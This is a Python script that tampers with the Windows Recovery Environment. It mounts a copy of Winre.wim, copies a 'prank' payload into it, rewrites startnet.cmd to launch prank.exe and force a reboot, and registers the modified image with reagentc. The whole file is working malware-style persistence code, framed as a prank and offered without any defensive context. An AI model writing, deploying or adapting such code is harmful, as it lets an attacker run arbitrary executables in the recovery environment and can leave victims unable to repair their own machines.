import os
import time
import shutil
import tempfile
import subprocess

LOG = os.path.join(tempfile.gettempdir(), "prank_log.txt")

def log(msg):
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%H:%M:%S')}] {msg}\n")
    except Exception:
        pass

def run(cmd):
    try:
        log("RUN: " + cmd)
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        out = (r.stdout or "")[:500]
        err = (r.stderr or "")[:500]
        log(f"RC={r.returncode} OUT={out} ERR={err}")
        return r.returncode
    except Exception as e:
        log(f"RUN EXC: {e}")
        return -1

def patch_winre(payload_dir):
    winre = r"C:\Windows\System32\Recovery\Winre.wim"
    if not os.path.exists(winre):
        log("Winre.wim not found")
        return False

    work = os.path.join(tempfile.gettempdir(), "winre_work")
    mount = os.path.join(work, "mount")
    scratch = os.path.join(work, "scratch")
    if os.path.exists(work):
        shutil.rmtree(work, ignore_errors=True)
    os.makedirs(mount, exist_ok=True)
    os.makedirs(scratch, exist_ok=True)

    orig_copy = os.path.join(work, "Winre.wim")
    try:
        shutil.copy2(winre, orig_copy)
    except Exception as e:
        log(f"copy wim FAIL: {e}")
        return False

    if run(f'dism /Mount-Image /ImageFile:"{orig_copy}" /Index:1 /MountDir:"{mount}" /ScratchDir:"{scratch}"') != 0:
        log("mount failed")
        return False

    committed = False
    try:
        dst = os.path.join(mount, "prank")
        os.makedirs(dst, exist_ok=True)
        for item in os.listdir(payload_dir):
            src = os.path.join(payload_dir, item)
            d = os.path.join(dst, item)
            if os.path.isdir(src):
                shutil.copytree(src, d, dirs_exist_ok=True)
            else:
                shutil.copy2(src, d)

        startnet = (
            "@echo off\r\n"
            "wpeinit\r\n"
            "echo Initializing recovery environment...\r\n"
            "timeout /t 2 >nul\r\n"
            "start /wait X:\\prank\\prank.exe --recovery\r\n"
            "shutdown /r /t 0\r\n"
        )
        startnet_path = os.path.join(mount, r"Windows\System32\startnet.cmd")
        with open(startnet_path, "w", encoding="utf-8") as f:
            f.write(startnet)
        log("startnet patched")

        if run(f'dism /Unmount-Image /MountDir:"{mount}" /Commit') != 0:
            log("commit failed")
            return False
        committed = True
    finally:
        if not committed:
            run(f'dism /Unmount-Image /MountDir:"{mount}" /Discard')

    run("reagentc /enable")
    if run(f'reagentc /setreimage /path "{orig_copy}" /target C:\\Windows') != 0:
        log("setreimage failed")
        return False
    log("winre patched ok")
    return True
